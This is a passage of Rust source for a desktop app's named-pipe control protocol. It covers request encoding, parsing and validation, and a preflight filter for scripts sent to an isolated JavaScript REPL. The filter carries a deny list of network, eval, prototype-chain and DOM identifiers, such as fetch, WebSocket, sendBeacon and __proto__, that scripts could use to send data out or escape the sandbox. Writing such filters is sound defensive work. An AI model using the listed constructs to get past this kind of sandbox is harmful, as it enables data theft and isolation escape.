/// (`cef-host/src/repl.rs` — network-denying `ResourceRequestHandler`, strict `DOCUMENT_CSP`,
/// single `DOCUMENT_URL` navigation gate, no external module loader, and OTR storage isolation).
/// This function provides an additional deterministic preflight filter on both the CLI client
/// and the Named Pipe server (`validate_pipe_command`) to reject script-size violations and
/// outbound network, timer-eval, DOM/navigation, prototype-chain, or module-loading constructs
/// before any payload reaches the host.
pub fn check_d3_isolated_script_policy(script: &str) -> Result<(), &'static str> {
    if !valid_repl_script(script) {
        return Err(BAD_REPL_SCRIPT);
    }
    if contains_d3_forbidden_js_construct(script) {
        return Err(D3_REPL_POLICY_DENIED);
    }
    Ok(())
}

fn is_d3_forbidden_identifier(ident: &str) -> bool {
    matches!(
        ident,
        "fetch"
            | "WebSocket"
            | "XMLHttpRequest"
            | "EventSource"
            | "Worker"
            | "SharedWorker"
            | "ServiceWorker"
            | "importScripts"
            | "RTCPeerConnection"
            | "webkitRTCPeerConnection"
            | "RTCDataChannel"
            | "WebTransport"
            | "sendBeacon"
            | "BroadcastChannel"
            | "import"
            | "require"
            | "eval"
            | "Function"
            | "Reflect"
            | "constructor"
            | "setTimeout"
            | "setInterval"
            | "document"
            | "location"
            | "Image"
            | "Audio"
            | "defaultView"
            | "getPrototypeOf"
            | "setPrototypeOf"
            | "__proto__"
            | "defineProperty"
            | "defineProperties"
            | "getOwnPropertyDescriptor"
            | "getOwnPropertyDescriptors"
            | "getOwnPropertyNames"
            | "createElement"
            | "srcdoc"
    )
}

fn is_d3_global_container(ident: &str) -> bool {
    matches!(
        ident,
        "window"
            | "globalThis"
            | "self"
            | "top"
            | "parent"
            | "frames"
            | "navigator"
            | "Object"
    )
}

fn is_js_control_paren_keyword(ident: &str) -> bool {
    matches!(ident, "if" | "while" | "for" | "with" | "switch" | "catch")
}

fn is_js_regex_prefix_expr_keyword(ident: &str) -> bool {
    matches!(
        ident,
        "return"
            | "throw"
            | "case"
            | "delete"
            | "void"
            | "typeof"
            | "yield"
            | "await"
            | "in"
            | "instanceof"
            | "of"
            | "new"
    )
}

fn is_js_regex_prefix_stmt_keyword(ident: &str) -> bool {
    matches!(ident, "else" | "do" | "try" | "finally" | "debugger")
}

fn is_js_line_terminator(ch: char) -> bool {
    matches!(ch, '\n' | '\r' | '\u{2028}' | '\u{2029}')
}

fn is_js_whitespace(ch: char) -> bool {
    ch.is_whitespace() || ch == '\u{feff}'
}

fn is_js_ident_start(ch: char) -> bool {
    ch.is_ascii_alphabetic() || matches!(ch, '_' | '$') || (!ch.is_ascii() && ch.is_alphabetic())
}

fn is_js_ident_continue(ch: char) -> bool {
    ch.is_ascii_alphanumeric()
        || matches!(ch, '_' | '$')
        || (!ch.is_ascii() && (ch.is_alphanumeric() || matches!(ch, '\u{200c}' | '\u{200d}')))
}

fn decode_hex_escape(chars: &mut std::iter::Peekable<std::str::Chars<'_>>, digits: usize) -> Option<char> {
    let mut val = 0u32;
    for _ in 0..digits {
        let ch = chars.next()?;
        val = (val << 4) | ch.to_digit(16)?;
    }
    char::from_u32(val)
}

fn decode_unicode_escape(chars: &mut std::iter::Peekable<std::str::Chars<'_>>) -> Option<char> {
    if chars.peek().copied() == Some('{') {
        chars.next();
        let mut val = 0u32;
        let mut count = 0usize;
        while let Some(&ch) = chars.peek() {
            if ch == '}' {
                chars.next();
                return (count > 0).then(|| char::from_u32(val)).flatten();
            }
            let digit = ch.to_digit(16)?;
            val = val.checked_mul(16)?.checked_add(digit)?;
            if val > 0x10_FFFF {
                return None;
            }
            chars.next();
            count += 1;
        }
        None
    } else {
        decode_hex_escape(chars, 4)
    }
}

fn read_js_identifier(
    first: Option<char>,
    chars: &mut std::iter::Peekable<std::str::Chars<'_>>,
) -> Option<String> {
    let mut out = String::new();
    match first {
        Some(ch) => out.push(ch),
        None => {
            if chars.next() != Some('u') {
                return None;
            }
            let decoded = decode_unicode_escape(chars)?;
            if !is_js_ident_start(decoded) {
                return None;
            }
            out.push(decoded);
        }
    }
    while let Some(&ch) = chars.peek() {
        if is_js_ident_continue(ch) {
            out.push(ch);
            chars.next();
        } else if ch == '\\' {
            chars.next();
            if chars.next() != Some('u') {
                return None;
            }
            let decoded = decode_unicode_escape(chars)?;
            if !is_js_ident_continue(decoded) {
                return None;
            }
            out.push(decoded);
        } else {
            break;
        }
    }
    Some(out)
}

fn skip_js_ws_and_comments(chars: &mut std::iter::Peekable<std::str::Chars<'_>>) -> Result<(), ()> {
    loop {
        while let Some(&ch) = chars.peek() {
            if is_js_whitespace(ch) {
                chars.next();
            } else {
                break;
            }
        }
        let cloned = chars.clone();
        let mut lookahead = cloned;
        if lookahead.next() == Some('/') {
            match lookahead.next() {
                Some('/') => {
                    chars.next();
                    chars.next();
                    for ch in chars.by_ref() {
                        if is_js_line_terminator(ch) {
                            break;
                        }
                    }
                    continue;
                }
                Some('*') => {
                    chars.next();
                    chars.next();
                    let mut closed = false;
                    while let Some(ch) = chars.next() {
                        if ch == '*' && chars.peek().copied() == Some('/') {
                            chars.next();
                            closed = true;
                            break;
                        }
                    }
                    if !closed {
                        return Err(());
                    }
                    continue;
                }
                _ => {}
            }
        }
        return Ok(());
    }
}

enum TemplateChunkEnd {
    Closed,
    Interpolation,
}

fn scan_js_quoted_string(
    quote: char,
    chars: &mut std::iter::Peekable<std::str::Chars<'_>>,
) -> Option<String> {
    let mut decoded = String::new();
    while let Some(ch) = chars.next() {
        if ch == quote {
            return Some(decoded);
        }
        if is_js_line_terminator(ch) && matches!(ch, '\n' | '\r') {
            return None;
        }
        if ch == '\\' {
            let esc = chars.next()?;
            match esc {
                'n' => decoded.push('\n'),
                'r' => decoded.push('\r'),
                't' => decoded.push('\t'),
                'x' => decoded.push(decode_hex_escape(chars, 2)?),
                'u' => decoded.push(decode_unicode_escape(chars)?),
                '\r' => {
                    if chars.peek().copied() == Some('\n') {
                        chars.next();
                    }
                }
                '\n' | '\u{2028}' | '\u{2029}' => {}
                other => decoded.push(other),
            }
        } else {
            decoded.push(ch);
        }
    }
    None
}

fn scan_js_template_chunk(
    chars: &mut std::iter::Peekable<std::str::Chars<'_>>,
) -> Option<(String, TemplateChunkEnd)> {
    let mut decoded = String::new();
    while let Some(ch) = chars.next() {
        if ch == '`' {
            return Some((decoded, TemplateChunkEnd::Closed));
        }
        if ch == '$' && chars.peek().copied() == Some('{') {
            chars.next();
            return Some((decoded, TemplateChunkEnd::Interpolation));
        }
        if ch == '\\' {
            let esc = chars.next()?;
            match esc {
                'n' => decoded.push('\n'),
                'r' => decoded.push('\r'),
                't' => decoded.push('\t'),
                'x' => decoded.push(decode_hex_escape(chars, 2)?),
                'u' => decoded.push(decode_unicode_escape(chars)?),
                '\r' => {
                    if chars.peek().copied() == Some('\n') {
                        chars.next();
                    }
                }
                '\n' | '\u{2028}' | '\u{2029}' => {}
                other => decoded.push(other),
            }
        } else {
            decoded.push(ch);
        }
    }
    None
}

fn scan_js_regex_literal(chars: &mut std::iter::Peekable<std::str::Chars<'_>>) -> bool {
    let mut in_char_class = false;
    while let Some(ch) = chars.next() {
        if is_js_line_terminator(ch) {
            return false;
        }
        if ch == '\\' {
            let Some(esc) = chars.next() else {
                return false;
            };
            if is_js_line_terminator(esc) {
                return false;
            }
            continue;
        }
        if ch == '[' {
            in_char_class = true;
        } else if ch == ']' {
            in_char_class = false;
        } else if ch == '/' && !in_char_class {
            while let Some(&flag) = chars.peek() {
                if flag.is_ascii_alphabetic() {
                    chars.next();
                } else if is_js_ident_continue(flag) || flag == '\\' {
                    return false;
                } else {
                    break;
                }
            }
            return true;
        }
    }
    false
}

fn scan_js_number_literal(first: char, chars: &mut std::iter::Peekable<std::str::Chars<'_>>) {
    let mut prev_exp = false;
    let _ = first;
    while let Some(&ch) = chars.peek() {
        if ch.is_ascii_alphanumeric() || matches!(ch, '_' | '.') {
            prev_exp = matches!(ch, 'e' | 'E');
            chars.next();
        } else if prev_exp && matches!(ch, '+' | '-') {
            prev_exp = false;
            chars.next();
        } else {
            break;
        }
    }
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum BraceKind {
    StmtBlock,
    ExprObject,
    BoundThisBody,
    ClassBody,
}

fn contains_d3_forbidden_js_construct(script: &str) -> bool {
    let mut chars = script.chars().peekable();
    let mut brace_depth = 0usize;
    let mut bound_this_depth = 0usize;
    let mut brace_stack: Vec<BraceKind> = Vec::new();
    let mut paren_is_stmt_head: Vec<bool> = Vec::new();
    let mut paren_is_fn_sig: Vec<bool> = Vec::new();
    let mut template_stack: Vec<usize> = Vec::new();
    let mut prev_punct: Option<char> = None;
    let mut can_start_regex = true;
    let mut after_control_kw = false;
    let mut prev_forces_expr_brace = false;
    let mut after_fn_or_method_sig = false;
    let mut saw_function_kw = false;
    let mut can_name_function = false;
    let mut saw_class_kw = false;
    let mut class_kw_paren_depth: Option<usize> = None;

    loop {
        if skip_js_ws_and_comments(&mut chars).is_err() {
            return true;
        }
        let Some(&ch) = chars.peek() else {
            return !template_stack.is_empty();
        };

        if ch == '/' && can_start_regex {
            chars.next();
            if !scan_js_regex_literal(&mut chars) {
                return true;
            }
            prev_punct = None;
            can_start_regex = false;
            after_control_kw = false;
            prev_forces_expr_brace = false;
            after_fn_or_method_sig = false;
            saw_function_kw = false;
            can_name_function = false;
            continue;
        }

        if ch == '\'' || ch == '"' {
            chars.next();
            let Some(decoded) = scan_js_quoted_string(ch, &mut chars) else {
                return true;
            };
            if matches!(prev_punct, Some('[' | '(' | ','))
                && is_d3_forbidden_identifier(decoded.trim())
            {
                return true;
            }
            prev_punct = None;
            can_start_regex = false;
            after_control_kw = false;
            prev_forces_expr_brace = false;
            after_fn_or_method_sig = false;
            saw_function_kw = false;
            can_name_function = false;
            continue;
        }

        if ch == '`' {
            chars.next();
            let Some((decoded, end)) = scan_js_template_chunk(&mut chars) else {
                return true;
            };
            if matches!(end, TemplateChunkEnd::Closed)
                && matches!(prev_punct, Some('[' | '(' | ','))
                && is_d3_forbidden_identifier(decoded.trim())
            {
                return true;
            }
            if matches!(end, TemplateChunkEnd::Interpolation) {
                template_stack.push(brace_depth);
                can_start_regex = true;
                prev_forces_expr_brace = true;
            } else {
                can_start_regex = false;
                prev_forces_expr_brace = false;
            }
            prev_punct = None;
            after_control_kw = false;
            after_fn_or_method_sig = false;
            saw_function_kw = false;
            can_name_function = false;
            continue;
        }

        if ch.is_ascii_digit()
            || (ch == '.' && {
                let mut look = chars.clone();
                look.next();
                look.peek().is_some_and(char::is_ascii_digit)
            })
        {
            let first = chars.next().unwrap_or('0');
            scan_js_number_literal(first, &mut chars);
            prev_punct = None;
            can_start_regex = false;
            after_control_kw = false;
            prev_forces_expr_brace = false;
            after_fn_or_method_sig = false;
            saw_function_kw = false;
            can_name_function = false;
            continue;
        }

        if is_js_ident_start(ch) || ch == '\\' {
            let was_prop_access = prev_punct == Some('.');
            let first = if ch == '\\' {
                chars.next();
                None
            } else {
                chars.next()
            };
            let Some(ident) = read_js_identifier(first, &mut chars) else {
                return true;
            };
            if is_d3_forbidden_identifier(&ident) {
                return true;
            }
            if !was_prop_access && ident == "this" {
                if skip_js_ws_and_comments(&mut chars).is_err() {
                    return true;
                }
                let mut look = chars.clone();
                let next_ch = look.next();
                // Bracket indexing (`this[...]`, `this?.[...]` ) is forbidden at every depth.
                if next_ch == Some('[') {
                    return true;
                }
                if next_ch == Some('?') && look.next() == Some('.') {
                    if skip_js_ws_and_comments(&mut look).is_err() {
                        return true;
                    }
                    if look.peek().copied() == Some('[') {
                        return true;
                    }
                }
                // Outside an object-method, class-method, or `function` body (`bound_this_depth == 0`,
                // including top-level `brace_depth == 0` and bare control blocks), `this` aliases
                // `globalThis`: require direct dotted property access (`this.x`).
                if bound_this_depth == 0 {
                    let mut dot_look = chars.clone();
                    if dot_look.next() != Some('.') || dot_look.peek().copied() == Some('.') {
                        return true;
                    }
                }
                prev_punct = None;
                can_start_regex = false;
                after_control_kw = false;
                prev_forces_expr_brace = false;
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
                continue;
            }
            if !was_prop_access && is_d3_global_container(&ident) {
                if skip_js_ws_and_comments(&mut chars).is_err() {
                    return true;
                }
                // Only direct dotted property access (`globalThis.x`, `Object.keys`) is permitted
                // on global containers; aliasing (`const O = Object`) or bracket indexing
                // (`Object["get" + "PrototypeOf"]`) is rejected fail-closed.
                let mut look = chars.clone();
                if look.next() != Some('.') || look.peek().copied() == Some('.') {
                    return true;
                }
            }
            if was_prop_access {
                can_start_regex = false;
                after_control_kw = false;
                prev_forces_expr_brace = false;
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
            } else if ident == "function" {
                can_start_regex = false;
                after_control_kw = false;
                prev_forces_expr_brace = false;
                after_fn_or_method_sig = false;
                saw_function_kw = true;
                can_name_function = true;
            } else if ident == "class" {
                can_start_regex = false;
                after_control_kw = false;
                prev_forces_expr_brace = false;
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
                saw_class_kw = true;
                class_kw_paren_depth = Some(paren_is_stmt_head.len());
            } else if is_js_control_paren_keyword(&ident) {
                can_start_regex = true;
                after_control_kw = true;
                prev_forces_expr_brace = false;
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
            } else if ident == "await" && after_control_kw {
                // `for await (...)`: preserve statement-head control keyword context across `await`.
                can_start_regex = true;
                after_control_kw = true;
                prev_forces_expr_brace = true;
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
            } else if is_js_regex_prefix_expr_keyword(&ident) {
                can_start_regex = true;
                after_control_kw = false;
                prev_forces_expr_brace = true;
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
            } else if is_js_regex_prefix_stmt_keyword(&ident) {
                can_start_regex = true;
                after_control_kw = false;
                prev_forces_expr_brace = false;
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
            } else {
                can_start_regex = false;
                after_control_kw = false;
                prev_forces_expr_brace = false;
                after_fn_or_method_sig = false;
                if saw_function_kw && can_name_function {
                    can_name_function = false;
                } else {
                    saw_function_kw = false;
                    can_name_function = false;
                }
            }
            prev_punct = None;
            continue;
        }

        chars.next();
        match ch {
            '(' => {
                let in_obj_or_class = matches!(
                    brace_stack.last().copied(),
                    Some(BraceKind::ExprObject | BraceKind::ClassBody)
                );
                paren_is_stmt_head.push(after_control_kw);
                // Track `function [name](...)`, object-literal method `f(a, b)`, or class method
                // `m(a, b)` signatures across the matching `)`.
                paren_is_fn_sig.push(saw_function_kw || (in_obj_or_class && !after_control_kw));
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
                after_control_kw = false;
                can_start_regex = true;
                prev_forces_expr_brace = true;
                prev_punct = Some('(');
            }
            ')' => {
                let is_stmt_head = paren_is_stmt_head.pop().unwrap_or(false);
                let is_fn_sig = paren_is_fn_sig.pop().unwrap_or(false);
                can_start_regex = is_stmt_head;
                after_fn_or_method_sig = is_fn_sig;
                can_name_function = false;
                after_control_kw = false;
                prev_forces_expr_brace = false;
                prev_punct = Some(')');
            }
            '[' => {
                can_start_regex = true;
                after_control_kw = false;
                prev_forces_expr_brace = true;
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
                prev_punct = Some('[');
            }
            ']' => {
                can_start_regex = false;
                after_control_kw = false;
                prev_forces_expr_brace = false;
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
                prev_punct = Some(']');
            }
            '{' => {
                brace_depth = brace_depth.saturating_add(1);
                let opens_class_body =
                    saw_class_kw && class_kw_paren_depth == Some(paren_is_stmt_head.len());
                let kind = if opens_class_body {
                    saw_class_kw = false;
                    class_kw_paren_depth = None;
                    BraceKind::ClassBody
                } else if after_fn_or_method_sig && prev_punct == Some(')') {
                    bound_this_depth = bound_this_depth.saturating_add(1);
                    BraceKind::BoundThisBody
                } else if prev_forces_expr_brace {
                    BraceKind::ExprObject
                } else {
                    BraceKind::StmtBlock
                };
                brace_stack.push(kind);
                can_start_regex = true;
                after_control_kw = false;
                prev_forces_expr_brace = false;
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
                prev_punct = Some('{');
            }
            '}' => {
                after_control_kw = false;
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
                saw_class_kw = false;
                class_kw_paren_depth = None;
                if template_stack.last().copied() == Some(brace_depth) {
                    template_stack.pop();
                    let Some((_, end)) = scan_js_template_chunk(&mut chars) else {
                        return true;
                    };
                    if matches!(end, TemplateChunkEnd::Interpolation) {
                        template_stack.push(brace_depth);
                        can_start_regex = true;
                        prev_forces_expr_brace = true;
                    } else {
                        can_start_regex = false;
                        prev_forces_expr_brace = false;
                    }
                    prev_punct = None;
                } else {
                    brace_depth = brace_depth.saturating_sub(1);
                    let popped = brace_stack.pop().unwrap_or(BraceKind::StmtBlock);
                    if popped == BraceKind::BoundThisBody {
                        bound_this_depth = bound_this_depth.saturating_sub(1);
                    }
                    can_start_regex = popped != BraceKind::ExprObject;
                    prev_forces_expr_brace = false;
                    prev_punct = Some('}');
                }
            }
            '=' if chars.peek().copied() == Some('>') => {
                chars.next();
                // Arrow function `() => { ... }` captures lexical `this`; do not treat as `BoundThisBody`.
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
                after_control_kw = false;
                can_start_regex = true;
                prev_forces_expr_brace = false;
                prev_punct = Some('>');
            }
            '+' | '-' => {
                if !can_start_regex && chars.peek().copied() == Some(ch) {
                    // Postfix `++` / `--`: subsequent `/` is division (`a++ / 2`).
                    chars.next();
                    can_start_regex = false;
                    prev_forces_expr_brace = false;
                } else {
                    can_start_regex = true;
                    prev_forces_expr_brace = true;
                }
                after_control_kw = false;
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
                prev_punct = Some(ch);
            }
            '.' => {
                can_start_regex = false;
                after_control_kw = false;
                prev_forces_expr_brace = false;
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
                prev_punct = Some('.');
            }
            ';' => {
                can_start_regex = true;
                after_control_kw = false;
                prev_forces_expr_brace = false;
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
                saw_class_kw = false;
                class_kw_paren_depth = None;
                prev_punct = Some(';');
            }
            ',' | ':' | '=' | '?' | '!' | '&' | '|' | '^' | '~' | '*' | '/' | '%' | '<' | '>' => {
                can_start_regex = true;
                after_control_kw = false;
                prev_forces_expr_brace = true;
                after_fn_or_method_sig = false;
                if ch != '*' {
                    saw_function_kw = false;
                    can_name_function = false;
                }
                prev_punct = Some(ch);
            }
            _ => {
                after_control_kw = false;
                after_fn_or_method_sig = false;
                saw_function_kw = false;
                can_name_function = false;
                prev_punct = Some(ch);
            }
        }
    }
}

#[derive(Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
struct MessageFields<Text> {
    text: Text,
}

#[derive(Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
struct QueueEditFields<Text> {
    timestamp: i64,
    text: Text,
}

#[derive(Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
struct QueueTimestampFields {
    timestamp: i64,
}

#[derive(Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
struct QueueMoveFields {
    timestamp: i64,
    // Only an explicit null asks to move to the end of the queue.
    #[serde(deserialize_with = "Option::deserialize")]
    before_timestamp: Option<i64>,
}

#[derive(Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
struct ExecStartFields<Text> {
    #[serde(default)]
    source: crate::ai_workspace::ExecSource,
    #[serde(default)]
    session_id: Option<String>,
    #[serde(default)]
    project_id: Option<String>,
    #[serde(default)]
    provider: Option<String>,
    #[serde(default)]
    model: Option<String>,
    prompt: Text,
    permission_mode: String,
}

#[derive(Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
struct ExecCancelFields {
    #[serde(default)]
    run_id: Option<String>,
}

#[derive(Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
struct ExecPollFields {
    run_id: String,
    after_seq: u64,
}

#[derive(Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
struct ReplEvalFields<Text> {
    profile_id: String,
    #[serde(default)]
    binding_id: Option<String>,
    script: Text,
    timeout_ms: u64,
    reset_context: bool,
}

#[derive(Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
struct ReplResetFields {
    profile_id: String,
    #[serde(default)]
    binding_id: Option<String>,
}

fn encode_request(action: &ControlAction, id: &str) -> Result<Vec<u8>, String> {
    let verb = action.verb();
    if !valid_target_id(verb, id) {
        return Err(BAD_REQUEST.into());
    }
    let mut frame = format!("{verb} {id}").into_bytes();
    let payload = match action {
        ControlAction::SendMessage { text } => {
            frame.push(b' ');
            serde_json::to_writer(&mut frame, &MessageFields { text })
        }
        ControlAction::QueueEdit { timestamp, text } => {
            frame.push(b' ');
            serde_json::to_writer(
                &mut frame,
                &QueueEditFields {
                    timestamp: *timestamp,
                    text,
                },
            )
        }
        ControlAction::QueueRemove { timestamp } | ControlAction::QueueSendNow { timestamp } => {
            frame.push(b' ');
            serde_json::to_writer(
                &mut frame,
                &QueueTimestampFields {
                    timestamp: *timestamp,
                },
            )
        }
        ControlAction::QueueMove {
            timestamp,
            before_timestamp,
        } => {
            frame.push(b' ');
            serde_json::to_writer(
                &mut frame,
                &QueueMoveFields {
                    timestamp: *timestamp,
                    before_timestamp: *before_timestamp,
                },
            )
        }
        _ => Ok(()),
    };
    payload.map_err(|_| BAD_REQUEST)?;
    frame.push(b'\n');
    if frame.len() > REQUEST_LIMIT {
        return Err(BAD_REQUEST.into());
    }
    Ok(frame)
}

fn validate_pipe_command(command: &PipeCommand) -> bool {
    match command {
        PipeCommand::ExecStart {
            session_id,
            project_id,
            provider,
            model,
            prompt,
            permission_mode,
            ..
        } => {
            valid_message_text(prompt)
                && valid_permission_mode(permission_mode)
                && session_id.as_deref().is_none_or(valid_uuid_v4)
                && project_id.as_deref().is_none_or(valid_uuid_v4)
                && provider.as_deref().is_none_or(valid_exec_provider)
                && model.as_deref().is_none_or(valid_identifier)
        }
        PipeCommand::ExecCancel { run_id } => run_id.as_deref().is_none_or(valid_identifier),
        PipeCommand::ExecPoll { run_id, .. } => valid_identifier(run_id),
        PipeCommand::ReplEval {
            profile_id,
            binding_id,
            script,
            timeout_ms,
            ..
        } => {
            valid_profile_id(profile_id)
                && binding_id.as_deref().is_none_or(valid_identifier)
                && check_d3_isolated_script_policy(script).is_ok()
                && valid_repl_timeout(*timeout_ms)
        }
        PipeCommand::ReplReset {
            profile_id,
            binding_id,
        } => valid_profile_id(profile_id) && binding_id.as_deref().is_none_or(valid_identifier),
    }
}

fn encode_pipe_command(command: &PipeCommand, id: &str) -> Result<Vec<u8>, String> {
    if !valid_uuid_v4(id) || !validate_pipe_command(command) {
        return Err(BAD_REQUEST.into());
    }
    if let PipeCommand::ExecStart {
        session_id: Some(sid),
        ..
    } = command
    {
        if sid != id {
            return Err(BAD_REQUEST.into());
        }
    }
    let verb = command.verb();
    let mut frame = format!("{verb} {id} ").into_bytes();
    let written = match command {
        PipeCommand::ExecStart {
            session_id,
            project_id,
            provider,
            model,
            prompt,
            permission_mode,
            source,
        } => serde_json::to_writer(
            &mut frame,
            &ExecStartFields {
                source: *source,
                session_id: session_id.clone(),
                project_id: project_id.clone(),
                provider: provider.clone(),
                model: model.clone(),
                prompt,
                permission_mode: permission_mode.clone(),
            },
        ),
        PipeCommand::ExecCancel { run_id } => serde_json::to_writer(
            &mut frame,
            &ExecCancelFields {
                run_id: run_id.clone(),
            },
        ),
        PipeCommand::ExecPoll { run_id, after_seq } => serde_json::to_writer(
            &mut frame,
            &ExecPollFields {
                run_id: run_id.clone(),
                after_seq: *after_seq,
            },
        ),
        PipeCommand::ReplEval {
            profile_id,
            binding_id,
            script,
            timeout_ms,
            reset_context,
        } => serde_json::to_writer(
            &mut frame,
            &ReplEvalFields {
                profile_id: profile_id.clone(),
                binding_id: binding_id.clone(),
                script,
                timeout_ms: *timeout_ms,
                reset_context: *reset_context,
            },
        ),
        PipeCommand::ReplReset {
            profile_id,
            binding_id,
        } => serde_json::to_writer(
            &mut frame,
            &ReplResetFields {
                profile_id: profile_id.clone(),
                binding_id: binding_id.clone(),
            },
        ),
    };
    written.map_err(|_| BAD_REQUEST)?;
    frame.push(b'\n');
    if frame.len() > DEV_REQUEST_LIMIT {
        return Err(BAD_REQUEST.into());
    }
    Ok(frame)
}

fn parse_fields<T: DeserializeOwned>(payload: &str) -> Option<T> {
    // serde accepts a struct represented as an array too. The wire uses
    // named fields only, with exactly one separator before the JSON object.
    if !payload.starts_with('{') || !payload.ends_with('}') {
        return None;
    }
    serde_json::from_str(payload).ok()
}

#[derive(Clone, Debug, PartialEq, Eq)]
enum WireRequest {
    Legacy(ControlAction),
    Dev(PipeCommand),
}

fn parse_wire_request(frame: &[u8]) -> Option<(WireRequest, &str)> {
    if frame.len() >= DEV_REQUEST_LIMIT {
        return None;
    }
    let mut fields = std::str::from_utf8(frame).ok()?.splitn(3, ' ');
    let verb = fields.next()?;
    let id = fields.next()?;
    let is_dev_verb = matches!(
        verb,
        "exec_start" | "exec_cancel" | "exec_poll" | "repl_eval" | "repl_reset"
    );
    if !is_dev_verb && frame.len() >= REQUEST_LIMIT {
        return None;
    }
    if !valid_target_id(verb, id) {
        return None;
    }
    let parsed = match (verb, fields.next()) {
        ("stop", None) => WireRequest::Legacy(ControlAction::Stop),
        ("archive", None) => WireRequest::Legacy(ControlAction::Archive),
        ("restore", None) => WireRequest::Legacy(ControlAction::Restore),
        ("delete", None) => WireRequest::Legacy(ControlAction::Delete),
        ("routine_pause", None) => WireRequest::Legacy(ControlAction::RoutinePause),
        ("routine_resume", None) => WireRequest::Legacy(ControlAction::RoutineResume),
        ("send_message", Some(payload)) => {
            let MessageFields { text }: MessageFields<String> = parse_fields(payload)?;
            if !valid_message_text(&text) {
                return None;
            }
            WireRequest::Legacy(ControlAction::SendMessage { text })
        }
        ("queue_edit", Some(payload)) => {
            let QueueEditFields { timestamp, text }: QueueEditFields<String> =
                parse_fields(payload)?;
            if !valid_message_text(&text) {
                return None;
            }
            WireRequest::Legacy(ControlAction::QueueEdit { timestamp, text })
        }
        ("queue_remove" | "queue_send_now", Some(payload)) => {
            let QueueTimestampFields { timestamp } = parse_fields(payload)?;
            if verb == "queue_remove" {
                WireRequest::Legacy(ControlAction::QueueRemove { timestamp })
            } else {
                WireRequest::Legacy(ControlAction::QueueSendNow { timestamp })
            }
        }
        ("queue_move", Some(payload)) => {
            let QueueMoveFields {
                timestamp,
                before_timestamp,
            } = parse_fields(payload)?;
            WireRequest::Legacy(ControlAction::QueueMove {
                timestamp,
                before_timestamp,
            })
        }
        ("exec_start", Some(payload)) => {
            let parsed: ExecStartFields<String> = parse_fields(payload)?;
            if parsed.session_id.as_deref().is_some_and(|sid| sid != id) {
                return None;
            }
            let cmd = PipeCommand::ExecStart {
                source: parsed.source,
                session_id: parsed.session_id,
                project_id: parsed.project_id,
                provider: parsed.provider,
                model: parsed.model,
                prompt: parsed.prompt,
                permission_mode: parsed.permission_mode,
            };
            if !validate_pipe_command(&cmd) {
                return None;
            }
            WireRequest::Dev(cmd)
        }
        ("exec_cancel", Some(payload)) => {
            let parsed: ExecCancelFields = parse_fields(payload)?;
            let cmd = PipeCommand::ExecCancel {
                run_id: parsed.run_id,
            };
            if !validate_pipe_command(&cmd) {
                return None;
            }
            WireRequest::Dev(cmd)
        }
        ("exec_poll", Some(payload)) => {
            let parsed: ExecPollFields = parse_fields(payload)?;
            let cmd = PipeCommand::ExecPoll {
                run_id: parsed.run_id,
                after_seq: parsed.after_seq,
            };
            if !validate_pipe_command(&cmd) {
                return None;
            }
            WireRequest::Dev(cmd)
        }
        ("repl_eval", Some(payload)) => {
            let parsed: ReplEvalFields<String> = parse_fields(payload)?;
            let cmd = PipeCommand::ReplEval {
                profile_id: parsed.profile_id,
                binding_id: parsed.binding_id,
                script: parsed.script,
                timeout_ms: parsed.timeout_ms,
                reset_context: parsed.reset_context,
            };
            if !validate_pipe_command(&cmd) {
                return None;
            }
            WireRequest::Dev(cmd)
        }
        ("repl_reset", Some(payload)) => {
            let parsed: ReplResetFields = parse_fields(payload)?;
            let cmd = PipeCommand::ReplReset {
                profile_id: parsed.profile_id,
                binding_id: parsed.binding_id,
            };
            if !validate_pipe_command(&cmd) {
                return None;
            }
            WireRequest::Dev(cmd)
        }
        _ => return None,
    };
    Some((parsed, id))
}

#[cfg(test)]
fn parse_request(frame: &[u8]) -> Option<(ControlAction, &str)> {
    match parse_wire_request(frame)? {
        (WireRequest::Legacy(action), id) => Some((action, id)),
        (WireRequest::Dev(_), _) => None,
    }
}

#[derive(Serialize, Deserialize)]
#[serde(tag = "status", rename_all = "snake_case", deny_unknown_fields)]
enum Reply {
    Stopped,
    Archived,
    Restored,
    Deleted,
    MessageAccepted,
    QueueEdited,
    QueueRemoved,
    QueueSentNow,
    QueueMoved,
    RoutinePaused,
    RoutineResumed,
    ExecStarted { data: ExecStartReply },
    ExecCancelled,
    ExecPolled { data: ExecPollReply },
    ReplEvaluated { data: ReplEvalReply },
    ReplResetDone { data: ReplResetReply },
    Rejected { error: String },
    Unknown,
}

impl Reply {
    fn success(action: &ControlAction) -> Self {
        match action {
            ControlAction::Stop => Self::Stopped,
            ControlAction::Archive => Self::Archived,
            ControlAction::Restore => Self::Restored,
            ControlAction::Delete => Self::Deleted,
            ControlAction::SendMessage { .. } => Self::MessageAccepted,
            ControlAction::QueueEdit { .. } => Self::QueueEdited,
            ControlAction::QueueRemove { .. } => Self::QueueRemoved,
            ControlAction::QueueSendNow { .. } => Self::QueueSentNow,
